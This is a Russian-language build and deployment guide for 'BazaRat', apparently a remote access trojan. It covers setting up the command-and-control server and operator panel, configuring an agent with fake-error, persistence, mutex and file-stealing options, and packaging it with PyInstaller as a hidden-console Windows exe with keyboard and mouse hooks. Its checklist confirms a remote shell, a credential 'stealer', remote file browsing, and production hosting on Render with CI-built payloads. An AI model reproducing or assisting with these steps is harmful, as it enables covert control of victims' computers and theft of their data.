# BUILD

## 0. Предусловия (Windows)

```powershell
winget install Python.Python.3.11
winget install Git.Git
winget install OpenJS.NodeJS.LTS
```

- [ ] Python 3.11 x64 в `PATH`
- [ ] `python --version` → 3.11.x
- [ ] Git настроен (`user.name`, `user.email`)

## 1. Репозиторий

```powershell
git clone <repo> bazarat-nextgen
cd bazarat-nextgen
```

## 2. Зависимости

```powershell
cd server
python -m venv .venv
.\.venv\Scripts\Activate.ps1
pip install -r requirements.txt

cd ..\agent
pip install -r requirements.txt

cd ..\panel
npm install
```

## 3. Локальная БД

```powershell
docker compose up -d db
copy .env.example .env
```

`.env`:

```dotenv
POSTGRES_PASSWORD=localpass
SECRET_KEY=<openssl rand -hex 32>
ADMIN_PASSWORD=localpass
PUBLIC_BASE_URL=http://127.0.0.1:8000
```

## 4. Миграции и сервер

```powershell
cd server
alembic upgrade head
uvicorn app.main:app --host 127.0.0.1 --port 8000 --reload
```

- [ ] `curl http://127.0.0.1:8000/api/health` → `{"status":"ok"}`

## 5. Панель (dev)

```powershell
cd panel
npm run dev
```

- [ ] логин `admin` / `localpass`

## 6. build_config.json

`agent\build_config.json`:

```json
{
  "server_url": "http://127.0.0.1:8000",
  "heartbeat": 30,
  "jitter": 20,
  "screen_quality": 65,
  "fake_error": true,
  "persistence": false,
  "startup_delay": 0,
  "mutex": "BazaRat-local01",
  "steal_paths": []
}
```

## 7. Сборка .exe

```powershell
cd agent
pyinstaller --noconfirm --clean --onefile --noconsole `
  --name BazaRat `
  --add-data "build_config.json;." `
  --hidden-import pynput.keyboard._win32 `
  --hidden-import pynput.mouse._win32 `
  --hidden-import win32timezone `
  --collect-submodules win32com `
  main.py
```

- [ ] `dist\BazaRat.exe` создан
- [ ] размер < 40 МБ
- [ ] запуск → агент в дашборде со статусом `online`

## 8. Проверка канала

- [ ] карточка агента видна
- [ ] терминал: `whoami` → ответ
- [ ] `stealer_run` → записи в Stealer
- [ ] `files_list` → дерево в FileManager
- [ ] SSE живёт 10+ минут без разрывов

## 9. .gitignore

```gitignore
agent/build_config.json
agent/build/
agent/dist/
agent/*.spec
**/__pycache__/
*.pyc
.env
panel/node_modules/
panel/dist/
data/
```

## 10. GitHub Actions

`.github/workflows/build-agent.yml` — как в Части 3.

```powershell
git add .github/workflows/build-agent.yml
git commit -m "ci: agent build"
git push
```

- [ ] Settings → Actions → General → Workflow permissions → **Read and write**
- [ ] Actions → build-agent → Run workflow → `server_url` = прод-URL
- [ ] артефакт `agent-exe` скачан

Тег-релиз:

```powershell
git tag v1.0.0
git push --tags
```

## 11. Render — БД

- [ ] New → Postgres → `bazarat-db` → Frankfurt → free
- [ ] скопировать Internal Connection String

## 12. Render — сервер

- [ ] New → Web Service → Docker
- [ ] repo, ветка `main`
- [ ] Dockerfile Path: `server/Dockerfile`
- [ ] Docker Context: `.`
- [ ] Instance: `starter`
- [ ] Health Check: `/api/health`
- [ ] Disk: `data` → `/data` → 10 GB

Env:

```
DATABASE_URL=<internal connection string>
SECRET_KEY=<generate>
ADMIN_USERNAME=admin
ADMIN_PASSWORD=<strong>
PUBLIC_BASE_URL=https://bazarat-server.onrender.com
STORAGE_DIR=/data/storage
BUILD_DIR=/data/builds
CORS_ORIGINS=["https://bazarat-panel.onrender.com"]
HEARTBEAT_TIMEOUT=90
```

- [ ] `curl https://bazarat-server.onrender.com/api/health`

## 13. Render — панель

- [ ] New → Static Site → repo, ветка `main`
- [ ] Build Command: `cd panel && npm install && npm run build`
- [ ] Publish Directory: `panel/dist`

Env:

```
VITE_API_BASE=https://bazarat-server.onrender.com/api
VITE_WS_BASE=wss://bazarat-server.onrender.com
```

Rewrite:

```
Source: /*
Destination: /index.html
Action: Rewrite
```

- [ ] CORS_ORIGINS на сервере = фактический домен панели
- [ ] логин в панели проходит
- [ ] `.exe` собран из Actions с прод-URL
- [ ] агент онлайн, задачи доходят

## 14. Anti-spin-down (free-план сервера)

- [ ] UptimeRobot → HTTP(s) → `https://bazarat-server.onrender.com/api/health` → 5 мин
- [ ] либо план `starter`

## 15. Ротация

```powershell
# новый SECRET_KEY → все агентские токены невалидны, агенты перерегистрируются
openssl rand -hex 32
```

- [ ] сменить `ADMIN_PASSWORD` в Render
- [ ] `alembic upgrade head` после каждой миграции
- [ ] чистить `/data/storage` по расписанию
